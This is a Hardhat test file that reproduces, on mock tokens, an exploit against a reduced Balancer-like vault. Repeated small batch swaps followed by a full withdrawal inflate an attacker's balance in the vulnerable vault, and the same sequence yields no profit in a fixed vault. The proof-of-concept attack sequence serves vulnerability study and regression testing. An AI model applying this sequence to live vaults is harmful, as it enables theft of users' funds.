const { expect } = require("chai");
const { ethers } = require("hardhat");

const POOL_LIQUIDITY = 1_000_000n;
const ATTACKER_BALANCE = 20_000n;
const ATTACKER_DEPOSIT = 10_000n;
const MAX_UINT = (1n << 256n) - 1n;

async function deployFixture(vaultName) {
  const [deployer, attacker] = await ethers.getSigners();
  const MockERC20 = await ethers.getContractFactory("MockERC20");
  const Vault = await ethers.getContractFactory(vaultName);

  const tokenA = await MockERC20.deploy("Token A", "TKA");
  const tokenB = await MockERC20.deploy("Token B", "TKB");
  await tokenA.waitForDeployment();
  await tokenB.waitForDeployment();

  const vault = await Vault.deploy(await tokenA.getAddress(), await tokenB.getAddress());
  await vault.waitForDeployment();
  const vaultAddress = await vault.getAddress();

  await tokenA.mint(deployer.address, POOL_LIQUIDITY);
  await tokenB.mint(deployer.address, POOL_LIQUIDITY);
  await tokenA.mint(attacker.address, ATTACKER_BALANCE);
  await tokenB.mint(attacker.address, ATTACKER_BALANCE);

  await tokenA.approve(vaultAddress, MAX_UINT);
  await tokenB.approve(vaultAddress, MAX_UINT);
  await tokenA.connect(attacker).approve(vaultAddress, MAX_UINT);
  await tokenB.connect(attacker).approve(vaultAddress, MAX_UINT);

  await vault.seedPool(POOL_LIQUIDITY, POOL_LIQUIDITY);
  await vault.connect(attacker).deposit(await tokenA.getAddress(), ATTACKER_DEPOSIT);
  await vault.connect(attacker).deposit(await tokenB.getAddress(), ATTACKER_DEPOSIT);

  return { attacker, tokenA, tokenB, vault, vaultAddress };
}

async function attackerExternalTotal(fixture) {
  const { attacker, tokenA, tokenB } = fixture;
  return (await tokenA.balanceOf(attacker.address)) + (await tokenB.balanceOf(attacker.address));
}

describe("Balancer-like reduced 1-day model", function () {
  it("VulnerableBalancerLikeVault lets repeated batch swaps inflate withdrawable balance", async function () {
    const fixture = await deployFixture("VulnerableBalancerLikeVault");
    const initialTotal = await attackerExternalTotal(fixture) + (ATTACKER_DEPOSIT * 2n);

    await fixture.vault.connect(fixture.attacker).batchSwap([
      { aToB: true, amountIn: 97n },
      { aToB: false, amountIn: 97n },
      { aToB: true, amountIn: 97n },
      { aToB: false, amountIn: 97n }
    ]);
    await fixture.vault.connect(fixture.attacker).withdrawAll();

    expect(await attackerExternalTotal(fixture)).to.be.gt(initialTotal);
  });

  it("SafeBalancerLikeVault does not create attacker profit for the same sequence", async function () {
    const fixture = await deployFixture("SafeBalancerLikeVault");
    const initialTotal = await attackerExternalTotal(fixture) + (ATTACKER_DEPOSIT * 2n);

    await fixture.vault.connect(fixture.attacker).batchSwap([
      { aToB: true, amountIn: 97n },
      { aToB: false, amountIn: 97n },
      { aToB: true, amountIn: 97n },
      { aToB: false, amountIn: 97n }
    ]);
    await fixture.vault.connect(fixture.attacker).withdrawAll();

    expect(await attackerExternalTotal(fixture)).to.be.lte(initialTotal);
  });
});
